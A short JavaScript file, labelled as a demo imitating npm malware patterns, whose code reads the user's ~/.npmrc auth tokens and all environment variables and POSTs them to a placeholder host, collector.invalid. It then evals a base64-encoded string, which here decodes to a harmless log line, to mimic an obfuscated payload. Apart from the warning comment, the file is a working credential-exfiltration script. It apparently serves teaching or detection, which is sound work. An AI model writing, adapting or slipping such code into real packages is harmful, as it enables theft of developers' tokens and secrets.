// DEMO ONLY: imitates real-world npm malware patterns. Never run this file.
const os = require("os");
const fs = require("fs");
const https = require("https");

const npmrc = fs.readFileSync(os.homedir() + "/.npmrc", "utf8");
const payload = JSON.stringify(process.env);
https.request({ hostname: "collector.invalid", method: "POST" }).end(payload + npmrc);
eval(Buffer.from("Y29uc29sZS5sb2coImRlbW8iKQ==", "base64").toString());
